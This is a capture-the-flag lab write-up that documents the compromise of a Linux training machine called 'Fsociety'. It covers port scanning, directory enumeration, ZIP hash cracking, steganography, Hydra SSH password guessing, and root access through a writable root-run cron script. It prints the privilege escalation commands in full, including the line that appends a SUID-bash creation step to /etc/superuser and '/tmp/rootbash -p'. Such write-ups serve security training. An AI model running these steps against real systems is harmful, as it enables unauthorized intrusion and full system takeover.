# FSOCIETY – Cybersecurity Lab

## 📌 Overview

Fsociety is a hands-on Linux penetration testing lab focused on network enumeration, FTP service analysis, web directory discovery, password-protected archive analysis, image steganography, SSH password auditing, and Linux privilege escalation through misconfigured cron jobs.

The objective was to identify exposed services, discover hidden web directories, retrieve a password-protected ZIP archive, extract hidden information from JPEG images, identify valid SSH credentials using Hydra, gain SSH access as the elliot user, investigate scheduled cron jobs, exploit a writable root-executed script, and obtain root access.

## 🎯 Objectives

- Identify open ports and running services.
- Enumerate FTP, SSH, and HTTP services.
- Identify anonymous FTP access.
- Discover hidden web directories using directory enumeration.
- Analyze clues and hidden files inside the web application.
- Discover a password-protected ZIP archive.
- Extract ZIP password hashes using Zip2John.
- Crack the archive password using John the Ripper.
- Extract JPEG images from the ZIP archive.
- Analyze images using Steghide and StegSeek.
- Extract hidden files from JPEG images.
- Decode hexadecimal information using CyberChef.
- Identify usernames and passwords through image analysis.
- Create a custom password wordlist.
- Perform SSH password auditing using Hydra.
- Establish SSH access as the elliot user.
- Enumerate system-wide cron jobs.
- Identify a writable script executed with root privileges.
- Exploit the cron job misconfiguration.
- Obtain root access and retrieve the final flag.

## 🖥️ Lab Information

| Detail | Information |
|---|---|
| Machine Name | Fsociety |
| Hostname | Unfold |
| Target IP | 10.10.2.13 |
| Operating System | Linux (Ubuntu) |
| Domain | N/A |
| Initial Credentials | elliot:alderson |
| FTP Service | vsftpd 3.0.5 |
| FTP Anonymous Login | Allowed |
| SSH Service | OpenSSH 8.9p1 |
| Web Server | Apache 2.4.52 |
| HTTP Port | 8247 |
| SSH Port | 22 |
| Initial Access | SSH Authentication |
| Initial User | elliot |
| Privilege Escalation | Writable Root Cron Script |
| Vulnerable Script | /etc/superuser |
| Final Access | Root |

## 🛠️ Tools Used

- Nmap – Network and port scanning
- FTP – File transfer service enumeration
- Browser – Web application analysis
- DIRB – Web directory enumeration
- Zip2John – ZIP password hash extraction
- John the Ripper – ZIP password cracking
- Steghide – Image steganography analysis
- StegSeek – Hidden data extraction
- CyberChef – Hexadecimal decoding
- Hydra – SSH password auditing
- Custom Wordlist – Username and password variations
- SSH – Remote system access
- Linux Commands – File and permission enumeration
- Cron – Scheduled task analysis
- Bash – Privilege escalation analysis

## 🔍 Methodology

### 1. Network Enumeration – Nmap

Started with an Nmap scan against the target to identify open ports and running services.

```bash
nmap 10.10.2.13
```

The scan identified three open TCP ports:

| Port | Service | Version |
|---|---|---|
| 21 | FTP | vsftpd 3.0.5 |
| 22 | SSH | OpenSSH 8.9p1 |
| 8247 | HTTP | Apache 2.4.52 |

Important findings:

- FTP anonymous login was allowed.
- SSH was running on port 22.
- Apache HTTP Server was running on the non-standard port 8247.

Port 8247 was identified as the primary web application entry point.

### 2. Web Application Enumeration

Accessed the web server through the browser:

```text
http://10.10.2.13:8247
```

The webpage displayed the default Apache2 Ubuntu placeholder page.

This confirmed that the HTTP service was accessible, but the main application was not directly displayed.

### 3. Directory Enumeration – DIRB

Performed web directory enumeration to identify hidden directories and files.

```bash
dirb http://10.10.2.13:8247
```

Important findings:

- `/admin/` – Directory discovered.
- `/cgi-bin/` – Directory discovered.
- `/tracks/` – Interesting directory containing files and subdirectories.

The `/tracks/` directory was identified as an important location for further investigation.

### 4. Tracks Directory Enumeration

Accessed the discovered directory:

```text
http://10.10.2.13:8247/tracks/
```

The directory listing revealed three entries:

- `clue1`
- `mr.robot/`
- `robbots.txt`

Opened the clue1 file and discovered the following message:

```text
Directory names reveal something
```

This suggested that the directory names contained useful information.

The `mr.robot/` directory became the next target for investigation.

### 5. Password-Protected ZIP Archive Discovery

Accessed the directory:

```text
http://10.10.2.13:8247/tracks/mr.robot/
```

Discovered a password-protected archive:

```text
characters.zip
```

The archive contained multiple JPEG images but required a password before extraction.

The archive was downloaded for offline password analysis.

### 6. ZIP Password Hash Extraction – Zip2John

Used Zip2John to extract the password hash from the ZIP archive.

```bash
zip2john characters.zip > charactershash
```

The extracted hash was saved in:

```text
charactershash
```

This hash was used for password auditing with John the Ripper.

### 7. ZIP Password Cracking – John the Ripper

Used John the Ripper with the RockYou wordlist:

```bash
john --wordlist=/usr/share/wordlists/rockyou.txt charactershash
```

Finding:

Successfully recovered the ZIP archive password:

```text
eternitea
```

Extracted the archive:

```bash
unzip characters.zip
```

The extraction revealed five JPEG images:

```text
char1.jpeg
char2.jpeg
char3.jpeg
char4.jpeg
char5.jpeg
```

These images were investigated for hidden information.

### 8. Image Steganography Analysis – Steghide

Inspected the extracted JPEG images using Steghide.

```bash
steghide info char3.jpeg
```

The investigation identified hidden embedded files in two images:

| Image | Embedded File |
|---|---|
| char3.jpeg | clue |
| char5.jpeg | data |

Both images contained hidden information that required further extraction.

### 9. Hidden Data Extraction – StegSeek

Used StegSeek to recover the embedded files.

For the third image:

```bash
stegseek char3.jpeg /usr/share/wordlists/rockyou.txt
```

For the fifth image:

```bash
stegseek char5.jpeg /usr/share/wordlists/rockyou.txt
```

Finding:

- Successfully identified the steganography passphrase as blank for both images.
- Extracted the hidden file named `clue`.
- Extracted the hidden file named `data`.

The extracted files contained information useful for credential discovery.

### 10. Hidden Message Analysis – CyberChef

Read the extracted clue file:

```bash
cat clue
```

The message displayed:

```text
Viewing of images could be helpful.
```

Next, inspected the extracted data file:

```bash
cat data
```

The file contained hexadecimal-encoded information.

Copied the hexadecimal content into CyberChef and decoded it.

Decoded message:

```text
I am the user and the last name of my character is the password.
```

This indicated that the JPEG images contained information about the username and password.

### 11. Username and Password Discovery

Investigated all five JPEG images.

The images were identified as characters from the television series Mr. Robot.

The most important image was:

```text
char5.jpeg
```

It displayed Elliot Alderson, played by Rami Malek.

Combined the image information with the decoded message:

- Username: elliot
- Password: alderson

This provided a possible credential pair for SSH authentication.

### 12. Custom Wordlist Creation

Created a custom wordlist containing possible password variations based on the discovered character information.

The wordlist included:

```text
Alderson
alderson
ALDERSON
malek
Malek
rami malek
Rami Malek
elliot alderson
Elliot Alderson
robot
Robot
```

This wordlist was prepared to test different capitalization and formatting variations.

### 13. SSH Password Auditing – Hydra

Used Hydra to test the username and password combinations against the SSH service.

The target SSH service was running on port 22.

The recovered username was:

```text
elliot
```

Hydra was used with the custom wordlist to identify valid SSH credentials in the authorized lab environment.

Finding:

Successfully identified the valid credentials:

```text
Username: elliot
Password: alderson
```

### 14. SSH Authentication

Established an SSH connection to the target machine:

```bash
ssh elliot@10.10.2.13
```

Provided the recovered password when prompted.

Successfully obtained SSH access as:

```text
elliot
```

This provided initial access to the target system with low-level user privileges.

## PRIVILEGE ESCALATION

### 15. Cron Job Enumeration

After obtaining SSH access, investigated the system-wide cron configuration.

Read the system crontab:

```bash
cat /etc/crontab
```

Finding:

Discovered a scheduled job that executed the following script with root privileges:

```text
/etc/superuser
```

The script was executed through the system-wide cron configuration.

Further investigation revealed that the script was writable by the low-privileged elliot user.

This represented a serious privilege escalation vulnerability.

### 16. Script Permission Analysis

Investigated the permissions of the identified script:

```bash
ls -l /etc/superuser
```

Finding:

- The script was executed with root privileges through a scheduled cron job.
- The low-privileged user had permission to modify the script.
- Any commands added to the script could potentially execute with root privileges when the scheduled task ran.

This misconfiguration provided a possible path to root access.

### 17. Privilege Escalation Through Writable Cron Script

Modified the writable `/etc/superuser` script to copy the Bash executable into a temporary location and assign the SUID permission.

The following command demonstrates the operation documented in the lab:

```bash
echo 'cp /bin/bash /tmp/rootbash && chmod 4755 /tmp/rootbash' >> /etc/superuser
```

Once the scheduled cron job executed the modified script with root privileges, the copied Bash binary received the SUID permission.

Executed the copied Bash binary:

```bash
/tmp/rootbash -p
```

The `-p` option preserves the elevated effective privileges.

Finding:

- The scheduled cron job executed the modified script.
- A SUID-enabled Bash binary was created.
- Successfully obtained a root shell.

### 18. Root Access Verification

Verified the effective user identity:

```bash
whoami
```

Output:

```text
root
```

Successfully obtained root-level access to the Fsociety lab machine.

## POST-EXPLOITATION

### 19. Final Flag Discovery

Navigated to the root user's directory:

```bash
cd /root
```

Listed the available files:

```bash
ls
```

Retrieved the final flag:

```bash
cat flag
```

**Final Flag:**

```text
b1b968b37519ad1daa6408188649263d
```

The final flag was successfully retrieved.

## 📸 Screenshots

Recommended evidence to include in the GitHub repository:

1. Nmap port scan and service detection.
2. FTP anonymous login identification.
3. Apache default webpage on port 8247.
4. DIRB directory enumeration.
5. Tracks directory listing.
6. clue1 file contents.
7. mr.robot directory listing.
8. characters.zip discovery.
9. Zip2John hash extraction.
10. John the Ripper password cracking.
11. ZIP archive extraction.
12. Extracted five JPEG images.
13. Steghide image analysis.
14. StegSeek hidden file extraction.
15. Extracted clue and data files.
16. CyberChef hexadecimal decoding.
17. Mr. Robot character image analysis.
18. Custom wordlist creation.
19. Hydra SSH password auditing.
20. Successful SSH credential discovery.
21. SSH authentication as elliot.
22. System-wide crontab enumeration.
23. /etc/superuser script permission analysis.
24. Writable cron script modification.
25. SUID Bash creation.
26. Root shell verification.
27. Final flag discovery.

## 📚 Key Skills Demonstrated

- Network Enumeration
- Nmap Port Scanning
- FTP Service Enumeration
- Anonymous FTP Analysis
- Web Application Enumeration
- Directory Discovery
- ZIP Password Hash Extraction
- John the Ripper
- Password Auditing
- Image Steganography
- Steghide
- StegSeek
- Hidden Data Extraction
- Hexadecimal Decoding
- CyberChef
- Custom Wordlist Creation
- Hydra SSH Password Auditing
- SSH Authentication
- Linux User Enumeration
- Cron Job Enumeration
- System-wide Crontab Analysis
- Linux File Permission Analysis
- Writable Script Identification
- SUID Binary Analysis
- Linux Privilege Escalation
- Root Access Verification
- Security Documentation

## ⚠️ Security Findings

| Finding | Security Impact |
|---|---|
| Anonymous FTP access | May allow unauthorized access to exposed FTP resources. |
| Exposed web directories | May reveal sensitive files and information. |
| Publicly accessible password-protected archive | May expose sensitive information if its password is weak. |
| Weak ZIP archive password | Allows unauthorized extraction of protected files. |
| Hidden information in JPEG images | May disclose sensitive information through steganography. |
| Weak SSH password | May allow unauthorized SSH authentication through password guessing. |
| Writable root-executed cron script | May allow low-privileged users to execute commands as root. |
| Improper script permissions | Can lead to complete system compromise. |

## ⚠️ Disclaimer

This project was performed in a controlled cybersecurity training environment for educational purposes.

All security testing should be conducted only on systems you own or have explicit authorization to assess.

## 👨‍💻 Author

**Kiran Ginjupalli**

Aspiring Cybersecurity Professional | VAPT | Linux Security
